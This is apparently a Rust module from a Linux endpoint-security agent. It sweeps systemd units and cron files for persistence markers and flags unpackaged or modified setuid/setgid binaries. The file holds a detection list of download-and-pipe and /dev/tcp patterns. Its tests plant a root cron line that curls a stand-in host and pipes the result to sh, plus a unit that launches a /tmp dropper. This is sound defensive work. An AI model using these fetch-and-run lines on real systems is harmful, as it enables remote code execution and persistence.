//! Boot-time persistence and set-id binary sweep.
//!
//! Real-time probes (`sys_enter_openat`, `sched_process_exec`) only see what
//! changes *after* the agent starts. A systemd unit, cron job, or unowned
//! setuid binary planted before the agent launched would stay invisible until
//! it next ran or was modified. This bounded, single-pass startup sweep scans
//! the standard Linux persistence and executable directories using a
//! caller-supplied provenance classifier.

use std::path::{Path, PathBuf};

use crate::provenance::Provenance;

pub const RULE_STARTUP_UNIT: &str = "persist.startup_suspicious_unit";
pub const RULE_STARTUP_SETID: &str = "privesc.startup_unowned_setid";

/// Every rule id this module can emit.
#[must_use]
pub const fn rule_ids() -> &'static [&'static str] {
    &[RULE_STARTUP_UNIT, RULE_STARTUP_SETID]
}

/// One finding produced by the boot-time sweep.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StartupFinding {
    pub rule_id: &'static str,
    pub path: PathBuf,
    pub detail: String,
    pub severity: u32, // milli-score (e.g. 850 = 0.85)
}

impl StartupFinding {
    #[must_use]
    pub fn suspicion(&self) -> f32 {
        #[allow(clippy::cast_precision_loss)]
        {
            self.severity as f32 / 1000.0
        }
    }
}

const SUSPICIOUS_EXEC_MARKERS: &[&str] = &[
    "/tmp/",
    "/var/tmp/",
    "/dev/shm/",
    "curl ",
    "wget ",
    "| sh",
    "| bash",
    "base64 -d",
    "/dev/tcp/",
];

/// Scan systemd unit directories and cron directories for suspicious entries:
/// `ExecStart=` pointing into temp dirs, download-and-pipe patterns, or
/// modified packaged executable targets.
#[must_use]
pub fn sweep_persistence_dirs(
    unit_dirs: &[&Path],
    cron_dirs: &[&Path],
    classify: &dyn Fn(&Path) -> Provenance,
) -> Vec<StartupFinding> {
    let mut findings = Vec::new();
    for dir in unit_dirs {
        let Ok(entries) = std::fs::read_dir(dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("");
            if ext != "service" && ext != "timer" {
                continue;
            }
            let Ok(text) = std::fs::read_to_string(&path) else {
                continue;
            };
            let mut unit_hit = None;
            for line in text.lines() {
                let trimmed = line.trim();
                let Some(val) = trimmed
                    .strip_prefix("ExecStart=")
                    .or_else(|| trimmed.strip_prefix("ExecStartPre="))
                else {
                    continue;
                };
                if let Some(marker) = SUSPICIOUS_EXEC_MARKERS.iter().find(|m| val.contains(**m)) {
                    unit_hit = Some(format!("ExecStart contains suspicious marker `{marker}`"));
                    break;
                }
                let exe = val
                    .trim_start_matches(['-', '@', '+', '!', ':'])
                    .split_whitespace()
                    .next()
                    .unwrap_or("");
                if exe.starts_with('/') {
                    let exe_path = Path::new(exe);
                    if exe_path.is_file() && classify(exe_path) == Provenance::PackagedModified {
                        unit_hit = Some(format!(
                            "ExecStart binary {exe} is modified from its package"
                        ));
                        break;
                    }
                }
            }
            if let Some(detail) = unit_hit {
                findings.push(StartupFinding {
                    rule_id: RULE_STARTUP_UNIT,
                    path,
                    detail,
                    severity: 850,
                });
            }
        }
    }

    for dir in cron_dirs {
        let Ok(entries) = std::fs::read_dir(dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            let Ok(text) = std::fs::read_to_string(&path) else {
                continue;
            };
            for line in text.lines() {
                let trimmed = line.trim();
                if trimmed.is_empty() || trimmed.starts_with('#') {
                    continue;
                }
                if let Some(marker) = SUSPICIOUS_EXEC_MARKERS
                    .iter()
                    .find(|m| trimmed.contains(**m))
                {
                    findings.push(StartupFinding {
                        rule_id: RULE_STARTUP_UNIT,
                        path: path.clone(),
                        detail: format!("cron entry contains suspicious marker `{marker}`"),
                        severity: 850,
                    });
                    break;
                }
            }
        }
    }
    findings
}

/// Scan a bounded list of directories (non-recursive) for setuid/setgid
/// regular files that are unpackaged or modified relative to the package DB.
#[must_use]
pub fn sweep_setid_dirs(
    dirs: &[&Path],
    classify: &dyn Fn(&Path) -> Provenance,
) -> Vec<StartupFinding> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mut findings = Vec::new();
        for dir in dirs {
            let Ok(entries) = std::fs::read_dir(dir) else {
                continue;
            };
            for entry in entries.flatten() {
                let Ok(ft) = entry.file_type() else {
                    continue;
                };
                if !ft.is_file() {
                    continue;
                }
                let path = entry.path();
                let Ok(md) = entry.metadata() else {
                    continue;
                };
                let mode = md.permissions().mode();
                if mode & 0o6000 == 0 {
                    continue;
                }
                match classify(&path) {
                    Provenance::Unpackaged => {
                        findings.push(StartupFinding {
                            rule_id: RULE_STARTUP_SETID,
                            path,
                            detail: format!(
                                "set-id binary (mode {mode:o}) is not owned by any installed package"
                            ),
                            severity: 900,
                        });
                    }
                    Provenance::PackagedModified => {
                        findings.push(StartupFinding {
                            rule_id: RULE_STARTUP_SETID,
                            path,
                            detail: format!(
                                "set-id binary (mode {mode:o}) differs from its package checksum"
                            ),
                            severity: 950,
                        });
                    }
                    Provenance::PackagedIntact | Provenance::Unknown => {}
                }
            }
        }
        findings
    }
    #[cfg(not(unix))]
    {
        let _ = (dirs, classify);
        Vec::new()
    }
}

/// Run the default Linux boot-time persistence and set-id sweep.
#[must_use]
pub fn run_linux_startup_sweep(classify: &dyn Fn(&Path) -> Provenance) -> Vec<StartupFinding> {
    let unit_dirs = [Path::new("/etc/systemd/system")];
    let cron_dirs = [Path::new("/etc/cron.d")];
    let setid_dirs = [
        Path::new("/usr/bin"),
        Path::new("/usr/sbin"),
        Path::new("/usr/local/bin"),
        Path::new("/usr/local/sbin"),
        Path::new("/tmp"),
        Path::new("/var/tmp"),
        Path::new("/dev/shm"),
    ];
    let mut out = sweep_persistence_dirs(&unit_dirs, &cron_dirs, classify);
    out.extend(sweep_setid_dirs(&setid_dirs, classify));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_suspicious_systemd_unit_and_cron_entry() {
        let dir = tempfile::tempdir().unwrap();
        let unit_dir = dir.path().join("units");
        let cron_dir = dir.path().join("cron.d");
        std::fs::create_dir_all(&unit_dir).unwrap();
        std::fs::create_dir_all(&cron_dir).unwrap();

        std::fs::write(
            unit_dir.join("evil.service"),
            "[Service]\nExecStart=/tmp/dropper --daemon\n",
        )
        .unwrap();
        std::fs::write(
            unit_dir.join("good.service"),
            "[Service]\nExecStart=/usr/bin/true\n",
        )
        .unwrap();
        std::fs::write(
            cron_dir.join("backdoor"),
            "* * * * * root curl http://example.invalid/x | sh\n",
        )
        .unwrap();

        let hits = sweep_persistence_dirs(&[unit_dir.as_path()], &[cron_dir.as_path()], &|_| {
            Provenance::Unpackaged
        });
        assert_eq!(hits.len(), 2);
        assert!(hits.iter().all(|h| h.rule_id == RULE_STARTUP_UNIT));
    }

    #[cfg(unix)]
    #[test]
    fn detects_unpackaged_setid_file_in_dir() {
        use std::os::unix::fs::PermissionsExt as _;
        let dir = tempfile::tempdir().unwrap();
        let bin = dir.path().join("suid_backdoor");
        std::fs::write(&bin, b"#!/bin/sh\n").unwrap();
        std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o4755)).unwrap();

        let hits = sweep_setid_dirs(&[dir.path()], &|_| Provenance::Unpackaged);
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].rule_id, RULE_STARTUP_SETID);
    }
}
